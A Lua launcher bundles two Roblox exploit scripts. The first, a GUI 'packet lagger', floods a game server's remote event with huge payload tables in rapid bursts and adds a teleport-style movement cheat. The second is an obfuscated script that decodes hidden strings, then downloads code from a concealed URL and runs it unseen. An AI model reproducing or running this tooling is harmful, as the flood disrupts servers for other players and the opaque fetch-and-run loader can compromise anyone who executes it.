-- Original sources are embedded unchanged; each runs in a separate task.
local function startScript(name, source)
    task.spawn(function()
        local chunk, compileError = loadstring(source, name)
        if not chunk then
            warn(name .. ': ' .. tostring(compileError))
            return
        end
        local ok, runtimeError = xpcall(chunk, function(message)
            return debug.traceback(tostring(message), 2)
        end)
        if not ok then
            warn(name .. ': ' .. tostring(runtimeError))
        end
    end)
end

startScript('VYNX', [=[
--// VYNX OG PACKET LAGGER
--// Merged: VYNX defense UI + violette packet lag + CFrame walk
--// Burst 3 · delay 0.02 · more aggressive
local Players = game:GetService("Players")
local RunService = game:GetService("RunService")
local UserInputService = game:GetService("UserInputService")
local TweenService = game:GetService("TweenService")
local HttpService = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local CoreGui = game:GetService("CoreGui")
local LocalPlayer = Players.LocalPlayer

-- ============ CONFIG ============
local CONFIG_FILE = "vynx_og_packet_lagger_config.json"
local config = {
    Intensity = 15000,
    Keybind = "V",
    CFrameStuds = 8,
    CFrameDelay = 0.1,
    CFrameEnabled = false,
    BackgroundId = "117448096316677",
    MainX = nil,
    MainY = nil,
}

local function saveConfig()
    if writefile then pcall(function() writefile(CONFIG_FILE, HttpService:JSONEncode(config)) end) end
end
if isfile and isfile(CONFIG_FILE) then
    local ok, data = pcall(function() return HttpService:JSONDecode(readfile(CONFIG_FILE)) end)
    if ok and type(data) == "table" then
        for k, v in pairs(data) do
            if config[k] ~= nil and type(v) == type(config[k]) then config[k] = v end
        end
    end
end

-- ============ COLORS & BACKGROUNDS ============
local C = {
    box = Color3.fromRGB(26, 20, 40),
    dark = Color3.fromRGB(16, 12, 26),
    accent = Color3.fromRGB(175, 95, 255),
    startBtn = Color3.fromRGB(150, 70, 230),
    white = Color3.fromRGB(255, 255, 255),
    gray = Color3.fromRGB(170, 160, 185),
    green = Color3.fromRGB(80, 255, 100),
    input = Color3.fromRGB(32, 24, 44),
}

local BG_OPTIONS = {
    { key = "bg1", label = "1", id = "117448096316677" },
    { key = "bg2", label = "2", id = "105743728371175" },
}

local FULL_H, MIN_H = 286, 48

-- ============ GUI SETUP (Delta-safe) ============
do
    local old = CoreGui:FindFirstChild("vynx og packet lagger")
    if old then old:Destroy() end
    local pg = LocalPlayer:FindFirstChild("PlayerGui")
    local old2 = pg and pg:FindFirstChild("vynx og packet lagger")
    if old2 then old2:Destroy() end
end

local screenGui = Instance.new("ScreenGui")
screenGui.Name = "vynx og packet lagger"
screenGui.ResetOnSpawn = false
screenGui.IgnoreGuiInset = true
pcall(function() screenGui.Parent = CoreGui end)
if not screenGui.Parent then screenGui.Parent = LocalPlayer:WaitForChild("PlayerGui") end

local main = Instance.new("Frame")
main.Size = UDim2.fromOffset(240, FULL_H)
main.Position = config.MainX and config.MainY
    and UDim2.fromOffset(config.MainX, config.MainY)
    or UDim2.new(0.5, -120, 0.5, -FULL_H / 2)
main.BackgroundColor3 = Color3.fromRGB(15, 10, 25)
main.BorderSizePixel = 0
main.Active = true
main.ClipsDescendants = true
main.Parent = screenGui
Instance.new("UICorner", main).CornerRadius = UDim.new(0, 14)

-- ============ BACKGROUND IMAGE LAYER ============
local bg = Instance.new("ImageLabel")
bg.Name = "VynxBackground"
bg.Size = UDim2.new(1, 0, 1, 0)
bg.ScaleType = Enum.ScaleType.Crop
bg.BackgroundTransparency = 1
bg.ImageTransparency = 0.15
bg.ImageColor3 = Color3.new(1, 1, 1)
bg.Active = false
bg.ZIndex = 2
bg.Parent = main
Instance.new("UICorner", bg).CornerRadius = UDim.new(0, 14)

local shade = Instance.new("Frame")
shade.Size = UDim2.new(1, 0, 1, 0)
shade.BackgroundColor3 = Color3.fromRGB(10, 5, 20)
shade.BackgroundTransparency = 0.55
shade.BorderSizePixel = 0
shade.Active = false
shade.ZIndex = 3
shade.Parent = main
Instance.new("UICorner", shade).CornerRadius = UDim.new(0, 14)

local PURPLE_REF = Color3.fromRGB(175, 95, 255)
local function bgTintFor(accent)
    local r = accent.R / PURPLE_REF.R
    local g = accent.G / PURPLE_REF.G
    local b = accent.B / PURPLE_REF.B
    local m = math.max(r, g, b, 1e-4)
    return Color3.new(r / m, g / m, b / m)
end

local function applyBackground(id)
    local chosen = tostring(id or "")
    local valid = false
    for _, opt in ipairs(BG_OPTIONS) do
        if opt.id == chosen then valid = true break end
    end
    if not valid then chosen = BG_OPTIONS[1].id end
    config.BackgroundId = chosen
    bg.Image = ""
    bg.Image = "rbxassetid://" .. config.BackgroundId
    bg.ImageColor3 = bgTintFor(C.accent)
end
applyBackground(config.BackgroundId)

-- ============ HEADER ============
local title = Instance.new("TextLabel")
title.BackgroundTransparency = 1
title.Position = UDim2.new(0, 14, 0, 8)
title.Size = UDim2.new(0, 120, 0, 20)
title.Font = Enum.Font.GothamBlack
title.Text = "VYNX"
title.TextColor3 = C.white
title.TextSize = 15
title.TextXAlignment = Enum.TextXAlignment.Left
title.ZIndex = 6
title.Parent = main

local sub = Instance.new("TextLabel")
sub.BackgroundTransparency = 1
sub.Position = UDim2.new(0, 14, 0, 28)
sub.Size = UDim2.new(0, 130, 0, 12)
sub.Font = Enum.Font.GothamBold
sub.Text = "OG PACKET LAGGER"
sub.TextColor3 = C.accent
sub.TextSize = 9
sub.TextXAlignment = Enum.TextXAlignment.Left
sub.ZIndex = 6
sub.Parent = main

local statusPill = Instance.new("TextButton")
statusPill.AnchorPoint = Vector2.new(0.5, 0)
statusPill.Position = UDim2.new(0.56, 0, 0, 10)
statusPill.Size = UDim2.fromOffset(56, 20)
statusPill.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
statusPill.BorderSizePixel = 0
statusPill.Text = "IDLE"
statusPill.TextColor3 = C.gray
statusPill.TextSize = 10
statusPill.Font = Enum.Font.GothamBlack
statusPill.AutoButtonColor = false
statusPill.ZIndex = 7
statusPill.Parent = main
Instance.new("UICorner", statusPill).CornerRadius = UDim.new(1, 0)

local bgToggleBtn = Instance.new("TextButton")
bgToggleBtn.AnchorPoint = Vector2.new(0, 0)
bgToggleBtn.Position = UDim2.new(0.56, 32, 0, 10)
bgToggleBtn.Size = UDim2.fromOffset(28, 20)
bgToggleBtn.BackgroundColor3 = C.accent
bgToggleBtn.BorderSizePixel = 0
bgToggleBtn.Text = "BG"
bgToggleBtn.TextColor3 = C.white
bgToggleBtn.TextSize = 9
bgToggleBtn.Font = Enum.Font.GothamBlack
bgToggleBtn.AutoButtonColor = false
bgToggleBtn.ZIndex = 7
bgToggleBtn.Parent = main
Instance.new("UICorner", bgToggleBtn).CornerRadius = UDim.new(0, 6)

local minimizeBtn = Instance.new("TextButton")
minimizeBtn.AnchorPoint = Vector2.new(1, 0)
minimizeBtn.Position = UDim2.new(1, -10, 0, 10)
minimizeBtn.Size = UDim2.fromOffset(24, 20)
minimizeBtn.BackgroundColor3 = Color3.fromRGB(20, 16, 30)
minimizeBtn.BorderSizePixel = 0
minimizeBtn.Text = "-"
minimizeBtn.TextColor3 = C.gray
minimizeBtn.TextSize = 14
minimizeBtn.Font = Enum.Font.GothamBlack
minimizeBtn.AutoButtonColor = false
minimizeBtn.ZIndex = 7
minimizeBtn.Parent = main
Instance.new("UICorner", minimizeBtn).CornerRadius = UDim.new(0, 6)

-- ============ BOX HELPERS ============
local contentParts = {}
local function makeBox(yPos, height, labelText)
    local box = Instance.new("Frame")
    box.Position = UDim2.new(0, 12, 0, yPos)
    box.Size = UDim2.new(1, -24, 0, height)
    box.BackgroundColor3 = C.box
    box.BackgroundTransparency = 0.35
    box.BorderSizePixel = 0
    box.ZIndex = 4
    box.Parent = main
    table.insert(contentParts, box)

    local lbl = Instance.new("TextLabel")
    lbl.BackgroundTransparency = 1
    lbl.Position = UDim2.new(0, 12, 0, 6)
    lbl.Size = UDim2.new(1, -24, 0, 10)
    lbl.Font = Enum.Font.GothamBold
    lbl.Text = labelText
    lbl.TextColor3 = C.gray
    lbl.TextSize = 8
    lbl.TextXAlignment = Enum.TextXAlignment.Left
    lbl.ZIndex = 6
    lbl.Parent = box
    return box
end

local function bigVal(box, text)
    local v = Instance.new("TextLabel")
    v.BackgroundTransparency = 1
    v.Position = UDim2.new(0, 12, 0, 18)
    v.Size = UDim2.new(1, -24, 0, 18)
    v.Font = Enum.Font.GothamBlack
    v.Text = text
    v.TextColor3 = C.white
    v.TextSize = 14
    v.TextXAlignment = Enum.TextXAlignment.Left
    v.ZIndex = 6
    v.Parent = box
    return v
end

local function stepBtn(parent, txt, xOff)
    local b = Instance.new("TextButton")
    b.AnchorPoint = Vector2.new(1, 0.5)
    b.Position = UDim2.new(1, xOff, 0.5, 6)
    b.Size = UDim2.fromOffset(24, 24)
    b.BackgroundColor3 = C.accent
    b.BorderSizePixel = 0
    b.Text = txt
    b.TextColor3 = C.white
    b.TextSize = 14
    b.Font = Enum.Font.GothamBlack
    b.AutoButtonColor = false
    b.ZIndex = 7
    b.Parent = parent
    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
    return b
end

-- ============ POWER ROW ============
local pwBox = makeBox(48, 48, "POWER")
local pwVal = bigVal(pwBox, tostring(config.Intensity))
local pwMinus = stepBtn(pwBox, "-", -42)
local pwPlus  = stepBtn(pwBox, "+", -12)

-- ============ KEYBIND ROW ============
local kbBox = makeBox(102, 36, "KEYBIND")
local keyBtn = Instance.new("TextButton")
keyBtn.AnchorPoint = Vector2.new(1, 0.5)
keyBtn.Position = UDim2.new(1, -12, 0.5, 0)
keyBtn.Size = UDim2.fromOffset(40, 22)
keyBtn.BackgroundColor3 = C.accent
keyBtn.BorderSizePixel = 0
keyBtn.Text = config.Keybind
keyBtn.TextColor3 = C.white
keyBtn.TextSize = 10
keyBtn.Font = Enum.Font.GothamBlack
keyBtn.AutoButtonColor = false
keyBtn.ZIndex = 7
keyBtn.Parent = kbBox
Instance.new("UICorner", keyBtn).CornerRadius = UDim.new(0, 7)

local listening, listenConn = false, nil
keyBtn.MouseButton1Click:Connect(function()
    if listening then
        if listenConn then listenConn:Disconnect(); listenConn = nil end
        listening = false
        keyBtn.Text = config.Keybind
        return
    end
    listening = true
    keyBtn.Text = "..."
    listenConn = UserInputService.InputBegan:Connect(function(input)
        if not listening then return end
        if input.UserInputType == Enum.UserInputType.Keyboard then
            if input.KeyCode ~= Enum.KeyCode.Escape and input.KeyCode ~= Enum.KeyCode.Unknown then
                config.Keybind = input.KeyCode.Name
                saveConfig()
            end
            listening = false
            keyBtn.Text = config.Keybind
            if listenConn then listenConn:Disconnect(); listenConn = nil end
        end
    end)
end)

-- ============ CFRAME WALK CARD ============
local walkBox = makeBox(144, 72, "CFRAME WALK")

local studsLabel = Instance.new("TextLabel")
studsLabel.BackgroundTransparency = 1
studsLabel.Position = UDim2.new(0, 12, 0, 22)
studsLabel.Size = UDim2.new(0, 36, 0, 20)
studsLabel.Font = Enum.Font.GothamBold
studsLabel.Text = "studs"
studsLabel.TextColor3 = C.gray
studsLabel.TextSize = 10
studsLabel.TextXAlignment = Enum.TextXAlignment.Left
studsLabel.ZIndex = 6
studsLabel.Parent = walkBox

local studsBox = Instance.new("TextBox")
studsBox.Position = UDim2.new(0, 48, 0, 22)
studsBox.Size = UDim2.new(0, 44, 0, 20)
studsBox.BackgroundColor3 = C.input
studsBox.BackgroundTransparency = 0.25
studsBox.BorderSizePixel = 0
studsBox.Text = tostring(config.CFrameStuds)
studsBox.Font = Enum.Font.GothamBold
studsBox.TextSize = 12
studsBox.TextColor3 = C.white
studsBox.ClearTextOnFocus = false
studsBox.ZIndex = 6
studsBox.Parent = walkBox
Instance.new("UICorner", studsBox).CornerRadius = UDim.new(0, 8)

local delayLabel = Instance.new("TextLabel")
delayLabel.BackgroundTransparency = 1
delayLabel.Position = UDim2.new(0, 12, 0, 46)
delayLabel.Size = UDim2.new(0, 36, 0, 18)
delayLabel.Font = Enum.Font.GothamBold
delayLabel.Text = "delay"
delayLabel.TextColor3 = C.gray
delayLabel.TextSize = 10
delayLabel.TextXAlignment = Enum.TextXAlignment.Left
delayLabel.ZIndex = 6
delayLabel.Parent = walkBox

local walkDelayBox = Instance.new("TextBox")
walkDelayBox.Position = UDim2.new(0, 48, 0, 46)
walkDelayBox.Size = UDim2.new(1, -128, 0, 18)
walkDelayBox.BackgroundColor3 = C.input
walkDelayBox.BackgroundTransparency = 0.25
walkDelayBox.BorderSizePixel = 0
walkDelayBox.Text = tostring(config.CFrameDelay)
walkDelayBox.Font = Enum.Font.GothamBold
walkDelayBox.TextSize = 12
walkDelayBox.TextColor3 = C.white
walkDelayBox.ClearTextOnFocus = false
walkDelayBox.ZIndex = 6
walkDelayBox.Parent = walkBox
Instance.new("UICorner", walkDelayBox).CornerRadius = UDim.new(0, 8)

local walkToggle = Instance.new("TextButton")
walkToggle.AnchorPoint = Vector2.new(1, 0.5)
walkToggle.Position = UDim2.new(1, -8, 0.5, 6)
walkToggle.Size = UDim2.fromOffset(72, 22)
walkToggle.BackgroundColor3 = C.input
walkToggle.BackgroundTransparency = 0.25
walkToggle.BorderSizePixel = 0
walkToggle.Text = "WALK"
walkToggle.TextColor3 = C.gray
walkToggle.TextSize = 11
walkToggle.Font = Enum.Font.GothamBlack
walkToggle.AutoButtonColor = false
walkToggle.ZIndex = 7
walkToggle.Parent = walkBox
Instance.new("UICorner", walkToggle).CornerRadius = UDim.new(0, 8)
local walkStroke = Instance.new("UIStroke", walkToggle)
walkStroke.Color = C.accent
walkStroke.Thickness = 1
walkStroke.Transparency = 0.5

studsBox.FocusLost:Connect(function()
    local v = tonumber(studsBox.Text) or config.CFrameStuds
    config.CFrameStuds = math.max(1, v)
    studsBox.Text = tostring(config.CFrameStuds)
    saveConfig()
end)
walkDelayBox.FocusLost:Connect(function()
    local v = tonumber(walkDelayBox.Text) or config.CFrameDelay
    config.CFrameDelay = math.max(0, v)
    walkDelayBox.Text = tostring(config.CFrameDelay)
    saveConfig()
end)

-- ============ BACKGROUND PICKER POPOVER ============
local bgPicker = Instance.new("Frame")
bgPicker.Position = UDim2.new(0.56, 10, 0, 34)
bgPicker.Size = UDim2.fromOffset(82, 46)
bgPicker.BackgroundColor3 = C.dark
bgPicker.BackgroundTransparency = 0.1
bgPicker.BorderSizePixel = 0
bgPicker.Visible = false
bgPicker.ZIndex = 10
bgPicker.Parent = main
Instance.new("UICorner", bgPicker).CornerRadius = UDim.new(0, 10)

local pickerStroke = Instance.new("UIStroke", bgPicker)
pickerStroke.Color = C.accent
pickerStroke.Thickness = 1.2

local bgButtons = Instance.new("Frame")
bgButtons.Position = UDim2.new(0, 6, 0, 6)
bgButtons.Size = UDim2.new(1, -12, 1, -12)
bgButtons.BackgroundTransparency = 1
bgButtons.BorderSizePixel = 0
bgButtons.Active = false
bgButtons.ZIndex = 11
bgButtons.Parent = bgPicker

local layout = Instance.new("UIListLayout", bgButtons)
layout.FillDirection = Enum.FillDirection.Horizontal
layout.HorizontalAlignment = Enum.HorizontalAlignment.Center
layout.VerticalAlignment = Enum.VerticalAlignment.Center
layout.Padding = UDim.new(0, 6)

local bgBtnRefs = {}
local function refreshBgButtons()
    for _, e in ipairs(bgBtnRefs) do
        local sel = (e.id == (config.BackgroundId or ""))
        e.stroke.Color = sel and C.accent or Color3.fromRGB(55, 55, 65)
        e.stroke.Thickness = sel and 1.8 or 1
        e.lbl.TextColor3 = sel and C.white or C.gray
    end
end

for _, opt in ipairs(BG_OPTIONS) do
    local btn = Instance.new("TextButton")
    btn.Size = UDim2.fromOffset(30, 32)
    btn.BackgroundColor3 = Color3.fromRGB(12, 12, 14)
    btn.BorderSizePixel = 0
    btn.Text = ""
    btn.AutoButtonColor = false
    btn.Active = true
    btn.ZIndex = 12
    btn.Parent = bgButtons
    Instance.new("UICorner", btn).CornerRadius = UDim.new(0, 8)

    local stroke = Instance.new("UIStroke", btn)
    stroke.Color = Color3.fromRGB(55, 55, 65)
    stroke.Thickness = 1
    stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

    local thumb = Instance.new("ImageLabel", btn)
    thumb.Size = UDim2.new(1, 0, 1, 0)
    thumb.BackgroundTransparency = 1
    thumb.Image = "rbxassetid://" .. opt.id
    thumb.ScaleType = Enum.ScaleType.Crop
    thumb.Active = false
    thumb.ZIndex = 12
    Instance.new("UICorner", thumb).CornerRadius = UDim.new(0, 8)

    local lbl = Instance.new("TextLabel", btn)
    lbl.Size = UDim2.new(1, 0, 1, 0)
    lbl.BackgroundTransparency = 1
    lbl.Text = opt.label
    lbl.TextColor3 = C.white
    lbl.TextSize = 11
    lbl.Font = Enum.Font.GothamBlack
    lbl.Active = false
    lbl.ZIndex = 13

    btn.MouseButton1Click:Connect(function()
        applyBackground(opt.id)
        refreshBgButtons()
        saveConfig()
        bgPicker.Visible = false
    end)

    bgBtnRefs[#bgBtnRefs + 1] = { id = opt.id, stroke = stroke, lbl = lbl }
end
refreshBgButtons()

bgToggleBtn.MouseButton1Click:Connect(function()
    bgPicker.Visible = not bgPicker.Visible
end)

-- ============ START BUTTON ============
local startBtn = Instance.new("TextButton")
startBtn.Position = UDim2.new(0, 12, 0, 222)
startBtn.Size = UDim2.new(1, -24, 0, 44)
startBtn.BackgroundColor3 = C.startBtn
startBtn.BorderSizePixel = 0
startBtn.Text = "START"
startBtn.TextColor3 = C.white
startBtn.TextSize = 16
startBtn.Font = Enum.Font.GothamBlack
startBtn.AutoButtonColor = false
startBtn.ZIndex = 6
startBtn.Parent = main
Instance.new("UICorner", startBtn).CornerRadius = UDim.new(0, 12)
table.insert(contentParts, startBtn)

-- ============ POWER STEP LOGIC ============
local function setPower(v)
    v = tonumber(v)
    if not v then v = config.Intensity end
    config.Intensity = math.clamp(math.floor(v), 1, 1000000)
    pwVal.Text = tostring(config.Intensity)
end
pwMinus.MouseButton1Click:Connect(function() setPower(config.Intensity - 1000) saveConfig() end)
pwPlus.MouseButton1Click:Connect(function()  setPower(config.Intensity + 1000) saveConfig() end)

-- ============ PACKET EVENT FETCHING ============
local Event
do
    local ok, net = pcall(function()
        local pkgs = ReplicatedStorage:WaitForChild("Packages", 5)
        return pkgs and pkgs:WaitForChild("Net", 5)
    end)
    if ok and net then
        local kids = net:GetChildren()
        Event = kids[6]
    end
end

-- ============ STATE ============
local active = false
local lagThread = nil
local cframeConn = nil
local lastWalkTime = 0

-- ============ CFRAME WALK LOGIC ============
local function startCFrameWalk()
    if cframeConn then return end
    cframeConn = RunService.RenderStepped:Connect(function()
        local char = LocalPlayer.Character
        if not char then return end
        local hum = char:FindFirstChildOfClass("Humanoid")
        local hrp = char:FindFirstChild("HumanoidRootPart")
        if not hum or not hrp then return end
        local mv = hum.MoveDirection
        if mv.Magnitude > 0 then
            local now = tick()
            if now - lastWalkTime >= config.CFrameDelay then
                lastWalkTime = now
                hrp.CFrame = hrp.CFrame + (mv * config.CFrameStuds)
            end
        end
    end)
end
local function stopCFrameWalk()
    if cframeConn then cframeConn:Disconnect(); cframeConn = nil end
end
local function paintWalk()
    if config.CFrameEnabled then
        walkToggle.Text = "WALK ON"
        walkToggle.BackgroundColor3 = C.accent
        walkToggle.TextColor3 = C.white
        walkStroke.Transparency = 0.1
    else
        walkToggle.Text = "WALK"
        walkToggle.BackgroundColor3 = C.input
        walkToggle.TextColor3 = C.gray
        walkStroke.Transparency = 0.5
    end
end
local function applyWalkState()
    paintWalk()
    if config.CFrameEnabled and active then startCFrameWalk() else stopCFrameWalk() end
end
walkToggle.MouseButton1Click:Connect(function()
    config.CFrameEnabled = not config.CFrameEnabled
    applyWalkState(); saveConfig()
end)

-- ============ PACKET LAG LOGIC (burst 3 · delay 0.02) ============
local BURST = 3
local DELAY = 0.02

local function paintRunning()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.green}):Play()
    startBtn.Text = "STOP"
    statusPill.Text = "ACTIVE"
    statusPill.TextColor3 = C.green
end
local function paintIdle()
    TweenService:Create(startBtn, TweenInfo.new(0.15), {BackgroundColor3 = C.startBtn}):Play()
    startBtn.Text = "START"
    statusPill.Text = "IDLE"
    statusPill.TextColor3 = C.gray
end

local function startLagging()
    if active then return end
    if not Event then return end
    setPower(config.Intensity)
    active = true
    paintRunning()
    lagThread = task.spawn(function()
        local lastInt = config.Intensity
        local payload = table.create(lastInt, function() end)
        while active do
            if config.Intensity ~= lastInt then
                lastInt = config.Intensity
                payload = table.create(lastInt, function() end)
            end
            for _ = 1, BURST do
                pcall(function() Event:FireServer(payload) end)
            end
            task.wait(DELAY)
        end
    end)
    applyWalkState()
end
local function stopLagging()
    if not active then return end
    active = false
    paintIdle()
    if lagThread then pcall(task.cancel, lagThread); lagThread = nil end
    applyWalkState()
end

startBtn.MouseButton1Click:Connect(function()
    if active then stopLagging() else startLagging() end
end)
UserInputService.InputBegan:Connect(function(input, gp)
    if listening then return end
    if not gp and input.UserInputType == Enum.UserInputType.Keyboard
        and input.KeyCode.Name == config.Keybind then
        if active then stopLagging() else startLagging() end
    end
end)

-- ============ MINIMIZE TOGGLE ============
local minimized = false
minimizeBtn.MouseButton1Click:Connect(function()
    minimized = not minimized
    if minimized then bgPicker.Visible = false end
    for _, part in ipairs(contentParts) do
        part.Visible = not minimized
    end
    TweenService:Create(main, TweenInfo.new(0.25), {Size = UDim2.fromOffset(240, minimized and MIN_H or FULL_H)}):Play()
    minimizeBtn.Text = minimized and "+" or "-"
end)

-- ============ DRAG ============
local dragging, dragStart, startPos = false
main.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
    end
end)
UserInputService.InputChanged:Connect(function(input)
    if not dragging then return end
    if input.UserInputType == Enum.UserInputType.MouseMovement
        or input.UserInputType == Enum.UserInputType.Touch then
        local delta = input.Position - dragStart
        main.Position = UDim2.new(
            startPos.X.Scale, startPos.X.Offset + delta.X,
            startPos.Y.Scale, startPos.Y.Offset + delta.Y
        )
    end
end)
UserInputService.InputEnded:Connect(function(input)
    if dragging and (input.UserInputType == Enum.UserInputType.MouseButton1
        or input.UserInputType == Enum.UserInputType.Touch) then
        dragging = false
        config.MainX = main.Position.X.Offset
        config.MainY = main.Position.Y.Offset
        saveConfig()
    end
end)

-- ============ INIT ============
paintWalk()
paintIdle()

print("[VYNX OG PACKET LAGGER] Loaded - burst 3 · delay 0.02 - press START or your keybind.")
]=])

startScript('bbbbb2', [=[
local O={";)9*>3#6)Z";";A-flHGC\',Jgb,XJKa/l]+O55KAm757XM1X@+RRJhNcU0n";";5hZ7W*u:K*)<!DUl3F;HnVkoPjJJ0XPdVQS(hBC>"}local function m(m)return O[m+58410]end for m,M in ipairs({{1,3},{1;2};{3,3}})do while M[1]<M[2]do O[M[1]],O[M[2]],M[1],M[2]=O[M[2]],O[M[1]],M[1]+1,M[2]-1 end end do local m=string.len local M={k=11;S=20;N=15,D=16;X=6;P=48;p=27,q=62;["7"]=36,x=9,["8"]=4;c=0;o=57,j=29;["2"]=49,U=13;l=35,["1"]=44,h=58,L=8,g=63,O=52;B=5,y=12;i=32,t=26;v=38;n=51,Q=23,V=1,K=40,["0"]=39,A=17,w=54;Y=46;I=47;["+"]=21,d=34;r=41,F=25,e=2,["/"]=43;["5"]=19;C=53;J=42,a=22,Z=56;z=50;M=30,m=18,s=24;G=61;T=33;["4"]=55,u=45,["3"]=3,W=60,f=31;H=10;b=7;["9"]=14,["6"]=37;R=28,E=59}local T=type local z=table.insert local E=table.concat local Q=O local p=string.char local P=math.floor local n={j=18,["*"]=36,k=53,I=25,["!"]=46;["4"]=76;p=8;q=66,["^"]=19;["+"]=35,["["]=68;["&"]=77,_=7,["3"]=54,["8"]=61,d=1,o=56,n=28;V=62,["5"]=31,e=70;H=23,A=33,K=32;i=44;[","]=82,["<"]=10,Y=71,G=37,["$"]=0,g=34;[">"]=63;M=21;U=20;N=14,["/"]=67;R=13,a=49;W=27;["#"]=24;["-"]=48,["0"]=57;["7"]=4;["\\"]=11;["\""]=60,r=73,u=39,P=29,["."]=42;["2"]=43,h=81,E=45,C=2;[")"]=26,m=75,[":"]=84,Z=83,Q=40;["6"]=16;["`"]=80;L=55;["@"]=9,s=47;["%"]=3;["="]=65;["1"]=51;["]"]=22;["?"]=5,b=72,["9"]=64,t=58,B=41,l=30,c=78;["\'"]=74;J=12;f=50,X=15,O=69,["("]=38;S=59;[";"]=6,F=52;T=79;D=17}local k=string.sub for O=1,#Q,1 do local t=Q[O]if T(t)=="string"then local T=k(t,1,1)if T=="_"then t=k(t,2)local T=m(t)local n={}local j=1 local h=0 local b=0 while j<=T do local O=k(t,j,j)local m=M[O]if m then h=h+m*(64^((3-b)))b=b+1 if b==4 then b=0 local O=P(h/65536)local m=P((h%65536)/256)local M=h%256 z(n,p(O,m,M))h=0 end elseif O=="="then z(n,p(P(h/65536)))if j>=T or k(t,j+1,j+1)~="="then z(n,p(P((h%65536)/256)))end break end j=j+1 end Q[O]=E(n)elseif T==";"then t=k(t,2)local M=m(t)local T={}local j=1 while j<=M do local O=(M-j)+1 local m=O>=5 and 5 or O local E=0 local Q=m>1 for O=0,4,1 do local M if O<m then local m=k(t,j+O,j+O)M=n[m]if not M then Q=false break end else M=84 end E=E*85+M end if Q then local O=P(E/16777216)%256 local M=P(E/65536)%256 local Q=P(E/256)%256 local n=E%256 if m==5 then z(T,p(O,M,Q,n))elseif m==4 then z(T,p(O,M,Q))elseif m==3 then z(T,p(O,M))elseif m==2 then z(T,p(O))end end j=j+m end Q[O]=E(T)end end end end;(getgenv())[m(-58407)]=m(-58408);(loadstring(game:HttpGet(m(-58409))))()]=])